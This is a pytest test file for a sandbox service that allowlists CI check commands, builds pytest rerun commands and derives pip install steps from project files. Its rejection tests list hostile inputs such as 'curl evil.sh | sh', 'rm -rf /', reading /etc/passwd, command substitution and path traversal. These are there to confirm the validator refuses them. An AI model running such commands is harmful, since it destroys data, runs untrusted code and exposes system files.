"""Which check runs in the sandbox, and how dependencies are installed (SPEC §3.6)."""

from pathlib import Path

import pytest

from apps.sandbox_service.commands import (
    DEFAULT_CHECK,
    JUNIT_PATH,
    check_command,
    is_allowed,
    with_reporting,
)
from apps.sandbox_service.install import install_commands

VENV = ["python", "-m", "venv", "--system-site-packages", "/deps/venv"]
PIP = ["/deps/venv/bin/pip", "install", "--no-input"]
PIP_UPGRADE = [*PIP, "pip>=25.1"]  # pip learned --group in 25.1


@pytest.mark.parametrize(
    ("raw", "expected"),
    [
        ("pytest -q", ["pytest", "-q"]),
        (
            "python -m pytest tests/test_x.py::test_y -x",
            ["python", "-m", "pytest", "tests/test_x.py::test_y", "-x"],
        ),
        ("ruff check .", ["ruff", "check", "."]),
        ("ruff format --check src", ["ruff", "format", "--check", "src"]),
        ("flake8 src --max-line-length=100", ["flake8", "src", "--max-line-length=100"]),
        ("mypy src", ["mypy", "src"]),
        ("python3 -m pytest -k 'not slow'", ["python3", "-m", "pytest", "-k", "not slow"]),
    ],
)
def test_allowlisted_ci_commands_are_used(raw: str, expected: list[str]) -> None:
    assert check_command(raw) == expected


@pytest.mark.parametrize(
    "raw",
    [
        None,
        "",
        "make test",
        "tox -e py312",
        "pytest; curl evil.sh | sh",
        "pytest && rm -rf /",
        "pytest $(cat /etc/passwd)",
        "pytest `id`",
        "pytest > /tmp/out",
        "bash -c 'pytest'",
        "pytest /etc/passwd",
        "pytest ../outside",
        "pip install -r requirements.txt",
        "pytest -q\nrm -rf /",
        "ruff",
    ],
)
def test_everything_else_falls_back_to_plain_pytest(raw: str | None) -> None:
    assert check_command(raw) == DEFAULT_CHECK == ["python", "-m", "pytest", "-q"]


def test_pytest_gets_junit_and_no_cache() -> None:
    assert with_reporting(["pytest", "-q"]) == [
        "pytest",
        "-q",
        "-p",
        "no:cacheprovider",
        "-p",
        "buildfix_canary",  # audit_2 H1: BuildFix's control test, from the sandbox image
        "-o",
        "junit_family=xunit1",
        f"--junitxml={JUNIT_PATH}",
    ]
    assert with_reporting(["ruff", "check", "."]) == ["ruff", "check", "."]


def test_is_allowed_is_the_executors_second_check() -> None:
    assert is_allowed(with_reporting(["python", "-m", "pytest", "-q"]))
    assert not is_allowed(["sh", "-c", "pytest"])
    assert not is_allowed(["pytest", "x;y"])
    assert not is_allowed([])


def make_repo(tmp_path: Path, files: dict[str, str]) -> Path:
    for name, content in files.items():
        (tmp_path / name).parent.mkdir(parents=True, exist_ok=True)
        (tmp_path / name).write_text(content)
    return tmp_path


def test_requirements_files_are_installed_in_order(tmp_path: Path) -> None:
    repo = make_repo(
        tmp_path, {"requirements.txt": "x", "requirements-dev.txt": "y", "setup.py": ""}
    )
    # field test S11: the project itself is installed too (setup.py here), after the files
    assert install_commands(repo) == [
        VENV,
        [*PIP, "-r", "requirements-dev.txt"],
        [*PIP, "-r", "requirements.txt"],
        [*PIP, "-e", "."],
    ]


def test_requirements_plus_a_src_layout_project_installs_both(tmp_path: Path) -> None:
    """Field test S11 (itsdangerous): requirements-dev.txt held only the test tools, and the
    package under src/ was never installed, so no test could import it."""
    repo = make_repo(
        tmp_path,
        {
            "requirements-dev.txt": "pytest",
            "pyproject.toml": "[project]\nname='a'\n[project.optional-dependencies]\ntest=['x']\n"
            "[dependency-groups]\ntests=['y']\n",
        },
    )
    assert install_commands(repo) == [
        VENV,
        [*PIP, "-r", "requirements-dev.txt"],
        PIP_UPGRADE,
        [*PIP, "--group", "tests", "-e", ".[test]"],
    ]


def test_requirements_without_a_project_install_only_the_files(tmp_path: Path) -> None:
    repo = make_repo(
        tmp_path, {"requirements.txt": "x", "pyproject.toml": "[tool.ruff]\nline-length=100\n"}
    )
    assert install_commands(repo) == [VENV, [*PIP, "-r", "requirements.txt"]]


def test_pyproject_with_test_extra(tmp_path: Path) -> None:
    repo = make_repo(
        tmp_path,
        {
            "pyproject.toml": "[project]\nname='a'\n[project.optional-dependencies]\ntest=['pytest']\n"
        },
    )
    assert install_commands(repo) == [VENV, [*PIP, "-e", ".[test]"]]


def test_pyproject_without_extras_and_setup_py(tmp_path: Path) -> None:
    assert install_commands(
        make_repo(tmp_path / "a", {"pyproject.toml": "[project]\nname='a'\n"})
    ) == [VENV, [*PIP, "-e", "."]]
    assert install_commands(
        make_repo(tmp_path / "b", {"setup.py": "from setuptools import setup"})
    ) == [VENV, [*PIP, "-e", "."]]


def test_pyproject_with_only_tool_config_is_not_installed(tmp_path: Path) -> None:
    repo = make_repo(
        tmp_path, {"pyproject.toml": "[tool.pytest.ini_options]\npythonpath=['src']\n"}
    )
    assert install_commands(repo) == [VENV]


def test_broken_pyproject_is_ignored(tmp_path: Path) -> None:
    assert install_commands(make_repo(tmp_path, {"pyproject.toml": "not [valid toml"})) == [VENV]


@pytest.mark.parametrize(
    ("argv", "expected"),
    [
        (["pytest", "-q"], ["python", "-P", "-m", "pytest", "-q"]),
        (["ruff", "check", "."], ["ruff", "check", "."]),  # a binary; no project imports
        (["ruff", "format", "--check"], ["ruff", "format", "--check"]),
        (["flake8", "src"], ["python", "-P", "-m", "flake8", "src"]),
        (["mypy", "src"], ["python", "-P", "-m", "mypy", "src"]),
        (["python", "-m", "pytest", "-q"], ["python", "-m", "pytest", "-q"]),
        (["python3", "-m", "mypy"], ["python3", "-m", "mypy"]),
    ],
)
def test_bare_tools_run_through_the_venv_python(argv: list[str], expected: list[str]) -> None:
    from apps.sandbox_service.commands import in_venv

    assert in_venv(argv) == expected


def test_rewritten_pytest_still_gets_junit() -> None:
    from apps.sandbox_service.commands import in_venv

    assert with_reporting(in_venv(["pytest", "-q"]))[-2:] == [
        "junit_family=xunit1",
        f"--junitxml={JUNIT_PATH}",
    ]


def test_rerun_command_runs_only_the_given_tests() -> None:
    from apps.sandbox_service.commands import RERUN_JUNIT_PATH, is_allowed_rerun, rerun_command

    argv = rerun_command(["tests/test_a.py::test_x", "tests/test_a.py::TestK::test_p[a b]"])
    assert argv == [
        "python",
        "-P",
        "-m",
        "pytest",
        "-q",
        "-p",
        "no:cacheprovider",
        "-p",
        "buildfix_canary",
        "-o",
        "junit_family=xunit1",
        f"--junitxml={RERUN_JUNIT_PATH}",
        "tests/test_a.py::test_x",
        "tests/test_a.py::TestK::test_p[a b]",
    ]
    assert is_allowed_rerun(argv)


@pytest.mark.parametrize(
    "node_id",
    [
        "-p",
        "--rootdir=/",
        "-x.py::t",
        "/etc/passwd.py::x",
        "../x/test_a.py::t",
        "tests/test_a.py::t\nx",
        "tests/../test_a.py::t",
        "tests/test_a.txt::t",
        "",
        "tests/test_a.py::" + "x" * 600,
    ],
)
def test_rerun_refuses_unsafe_node_ids(node_id: str) -> None:
    from apps.sandbox_service.commands import is_allowed_rerun, rerun_command, safe_node_id

    assert not safe_node_id(node_id)
    with pytest.raises(ValueError):
        rerun_command([node_id])
    assert not is_allowed_rerun(["python", "-P", "-m", "pytest", node_id])


@pytest.mark.parametrize(
    ("check", "carried"),
    [
        (["pytest", "-q", "-c", "ci/pytest.ini", "tests/unit"], ["-c", "ci/pytest.ini"]),
        (["pytest", "--rootdir=backend", "-x", "-k", "cart"], ["--rootdir=backend"]),
        (["pytest", "--rootdir", "backend", "-m", "fast"], ["--rootdir", "backend"]),
        (["python", "-m", "pytest", "-p", "shop.plugin", "-q"], ["-p", "shop.plugin"]),
        (
            ["pytest", "--config-file=ci.ini", "-o", "xfail_strict=true"],
            ["--config-file=ci.ini", "-o", "xfail_strict=true"],
        ),
        (["pytest", "--import-mode=importlib", "tests"], ["--import-mode=importlib"]),
        (["pytest", "-q"], []),
    ],
)
def test_rerun_keeps_the_ci_configuration_and_swaps_only_the_selection(
    check: list[str], carried: list[str]
) -> None:
    from apps.sandbox_service.commands import RERUN_JUNIT_PATH, is_allowed_rerun, rerun_command

    argv = rerun_command(["tests/test_a.py::test_x"], check=check)
    assert argv == [
        "python",
        "-P",
        "-m",
        "pytest",
        "-q",
        *carried,
        "-p",
        "no:cacheprovider",
        "-p",
        "buildfix_canary",
        "-o",
        "junit_family=xunit1",
        f"--junitxml={RERUN_JUNIT_PATH}",
        "tests/test_a.py::test_x",
    ]
    assert is_allowed_rerun(argv)
    # selection flags from the CI command (-x, -k, -m, paths) never come along
    assert not {"-x", "-k", "-m", "cart", "fast", "tests/unit", "tests"} & set(argv[5:])


@pytest.mark.parametrize(
    "extra",
    [["-c", "/etc/passwd"], ["--rootdir=../.."], ["-k", "x"], ["-p"], ["--basetemp", "x"]],
)
def test_rerun_check_refuses_other_or_unsafe_options(extra: list[str]) -> None:
    from apps.sandbox_service.commands import RERUN_JUNIT_PATH, is_allowed_rerun

    argv = [
        "python",
        "-P",
        "-m",
        "pytest",
        "-q",
        *extra,
        "-p",
        "no:cacheprovider",
        "-p",
        "buildfix_canary",
        "-o",
        "junit_family=xunit1",
        f"--junitxml={RERUN_JUNIT_PATH}",
        "tests/test_a.py::test_x",
    ]
    assert not is_allowed_rerun(argv)


# -- dependency groups (PEP 735), field test itsdangerous 2026-12-22 --------------------------


@pytest.mark.parametrize("group", ["tests", "test", "testing"])
def test_a_test_dependency_group_is_installed_with_the_project(tmp_path: Path, group: str) -> None:
    repo = make_repo(
        tmp_path,
        {
            "pyproject.toml": (
                "[project]\nname='a'\n[dependency-groups]\n"
                f"dev=['ruff']\n{group}=['freezegun', 'pytest']\n"
            )
        },
    )
    assert install_commands(repo) == [VENV, PIP_UPGRADE, [*PIP, "--group", group, "-e", "."]]


def test_a_group_and_a_test_extra_are_both_installed(tmp_path: Path) -> None:
    repo = make_repo(
        tmp_path,
        {
            "pyproject.toml": "[project]\nname='a'\n[project.optional-dependencies]\n"
            "test=['x']\n[dependency-groups]\ntests=['y']\n"
        },
    )
    assert install_commands(repo)[-1] == [*PIP, "--group", "tests", "-e", ".[test]"]


def test_a_group_without_a_project_table_installs_just_the_group(tmp_path: Path) -> None:
    repo = make_repo(tmp_path, {"pyproject.toml": "[dependency-groups]\ntests=['pytest']\n"})
    assert install_commands(repo) == [VENV, PIP_UPGRADE, [*PIP, "--group", "tests"]]


def test_other_groups_alone_change_nothing(tmp_path: Path) -> None:
    repo = make_repo(
        tmp_path, {"pyproject.toml": "[project]\nname='a'\n[dependency-groups]\ndocs=['sphinx']\n"}
    )
    assert install_commands(repo) == [VENV, [*PIP, "-e", "."]]


@pytest.mark.parametrize(
    "command",
    [
        PIP_UPGRADE,
        [*PIP, "--group", "tests", "-e", "."],
        [*PIP, "--group", "test", "-e", ".[test]"],
        [*PIP, "--group", "testing"],
    ],
)
def test_the_executor_allows_the_group_commands(command: list[str]) -> None:
    from apps.sandbox_service.install import is_allowed_install

    assert is_allowed_install(command)


@pytest.mark.parametrize(
    "command",
    [
        [*PIP, "pip>=99"],
        [*PIP, "pip"],
        [*PIP, "--group", "evil", "-e", "."],
        [*PIP, "--group", "tests", "-e", "/abs"],
        [*PIP, "--group", "tests", "-e", "../up"],
        [*PIP, "--group", "tests", "-r", "requirements.txt"],
        [*PIP, "--group", "tests", "-e", ".", "--index-url", "http://x"],
        [*PIP, "--group", "tests:../x"],
        [*PIP, "--group", "pyproject.toml:tests"],
        [*PIP, "-e", ".", "--group", "tests"],
    ],
)
def test_the_executor_refuses_other_group_or_pip_commands(command: list[str]) -> None:
    from apps.sandbox_service.install import is_allowed_install

    assert not is_allowed_install(command)
